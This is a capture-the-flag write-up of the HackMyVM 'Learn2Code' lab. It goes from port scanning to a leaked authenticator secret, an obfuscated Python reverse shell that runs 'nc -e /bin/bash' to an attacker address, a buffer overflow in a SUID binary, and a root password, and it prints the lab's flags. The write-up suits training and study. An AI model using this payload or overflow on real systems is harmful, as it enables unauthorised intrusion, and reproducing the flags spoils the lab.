---
date: 2025-02-21T17:17:39+08:00
title : 'HackMyVM-Learn2Code'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.1.62 --min-rate 10000 -o nmapscan/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2025-02-21 04:15 EST
Nmap scan report for 192.168.1.62
Host is up (0.43s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE
80/tcp open  http
MAC Address: 08:00:27:01:51:8C (PCS Systemtechnik/Oracle VirtualBox virtual NIC)


$ gobuster dir -u http://192.168.1.62/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x html,php,txt,zip,bak --random-agent
/.php                 (Status: 403) [Size: 277]
/.html                (Status: 403) [Size: 277]
/index.php            (Status: 200) [Size: 1161]
/includes             (Status: 301) [Size: 315] [--> http://192.168.1.62/includes/]
/todo.txt             (Status: 200) [Size: 51]
/.php                 (Status: 403) [Size: 277]
/.html                (Status: 403) [Size: 277]
/server-status        (Status: 403) [Size: 277]

$ curl 'http://192.168.1.62/index.php'
<!DOCTYPE html>
<HTML>
        <head>
                <title>Access system</title>

                <!-- Configurations -->
                <meta charset="utf-8">
                <meta http-equiv="X-UA-Compatible" content="IE=edge">
                <meta name="viewport" content="width=device-width, initial-scale=1">

                <!-- Styles -->
                <link href="includes/css/style.css" rel="stylesheet">
                <link href="includes/css/bootstrap.min.css" rel="stylesheet">

                <!-- JavaScript -->
                <script src="includes/js/jquery-3.4.1.min.js"></script>
                <script src="includes/js/bootstrap.min.js"></script>
                <script src="includes/js/custom_lib.js"></script>
                <script src="includes/js/functions.js"></script>
        </head>
        <body>
                <div class="container">
                        <div class="row d-flex justify-content-center h-100">
                                <div class="col-md-6 boxWrap">
                                        <label for="code">Type the Google Authenticator code:</label><br>
                                        <span class="result">Wrong code!</span>
                                        <input type="number" class="form-control text-center" min-length="6" max-length="6" id="code" name="code">
                                        <button type="button" class="btn btn-primary btn-block" onclick="check_code();">Access</button>
                                </div>
                        </div>
                </div>
        </body>
</HTML>

$ curl 'http://192.168.1.62/todo.txt'
******* Remember to delete the bak files!! *******




$ diff access.php access.php.bak
0a1,16
> <?php
>       require_once 'GoogleAuthenticator.php';
>       $ga = new PHPGangsta_GoogleAuthenticator();
>       $secret = "S4I22IG3KHZIGQCJ";
>
>       if ($_POST['action'] == 'check_code') {
>               $code = $_POST['code'];
>               $result = $ga->verifyCode($secret, $code, 1);
>
>               if ($result) {
>                       include('coder.php');
>               } else {
>                       echo "wrong";
>               }
>       }
> ?>
```

\ 文件末尾没有换行符

```text
$ cat v.py
import pyotp
# 密钥（Base32编码）
secret_key = "S4I22IG3KHZIGQCJ"
# 创建一个TOTP对象
totp = pyotp.TOTP(secret_key)
# 获取当前时间的验证码
current_code = totp.now()
print (current_code)

$ python v.py
191125
```

一眼 python 脚本

构造一下

变形python反弹:

```text
a='o'+'s';mod=__import__(a);mod.popen('nc+-e+/bin/bash+192.168.1.32+1234').read()
```

成功反弹

```text
www-data@Learn2Code:/var/www/html/includes/php$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@Learn2Code:/$ find / -perm -u=s -type f 2>/dev/null
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/bin/chsh
/usr/bin/mount
/usr/bin/passwd
/usr/bin/su
/usr/bin/newgrp
/usr/bin/umount
/usr/bin/gpasswd
/usr/bin/MakeMeLearner
/usr/bin/chfn

www-data@Learn2Code:/$ /usr/bin/MakeMeLearner
MakeMeLearner: please specify an argument

www-data@Learn2Code:/$ /usr/bin/MakeMeLearner 3423
Change the 'modified' variable value to '0x61626364' to be a learnerTry again, you got 0x00000000

www-data@Learn2Code:/$ scp /usr/bin/MakeMeLearner dingtom@192.168.1.32:/home/dingtom
```

简单逆向

```text
$ msf-pattern_create -l 200
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag

$ ./MakeMeLearner Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag
Change the 'modified' variable value to '0x61626364' to be a learnerTry again, you got 0x63413563
```

段错误

```text
$ python -c 'print("A"*76)'
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA

$ msf-pattern_offset -q 0x63413563
[*] Exact match at offset 76

$ ./MakeMeLearner AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBB
Change the 'modified' variable value to '0x61626364' to be a learnerTry again, you got 0x42424242

www-data@Learn2Code:/$ MakeMeLearner AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAdcba
learner@Learn2Code:/$ id
uid=1000(learner) gid=33(www-data) groups=33(www-data)

learner@Learn2Code:/home/learner$ cat user.txt
N1c3m0veMat3!

learner@Learn2Code:/home/learner$ ls -la
total 44
dr-x------ 2 learner learner  4096 Sep 28  2020 .
drwxr-xr-x 3 root    root     4096 Sep 28  2020 ..
lrwxrwxrwx 1 root    root        9 Sep 28  2020 .bash_history -> /dev/null
-rw-r--r-- 1 learner learner   220 Sep 28  2020 .bash_logout
-rw-r--r-- 1 learner learner  3526 Sep 28  2020 .bashrc
-rw-r--r-- 1 learner learner   807 Sep 28  2020 .profile
-r-x------ 1 learner learner 16608 Sep 28  2020 MySecretPasswordVault
-r-------- 1 learner learner    14 Sep 28  2020 user.txt

learner@Learn2Code:/home/learner$ chmod 777 .
learner@Learn2Code:/home/learner$ ./MySecretPasswordVault
If you are a learner, i'm sure you know what to do with me.




NOI98hOIhj)(Jj

learner@Learn2Code:/home$ su
Password:NOI98hOIhj)(Jj

root@Learn2Code:~# id
uid=0(root) gid=0(root) groups=0(root)

root@Learn2Code:~# cat root.txt
Y0uG0TitbR0!
```
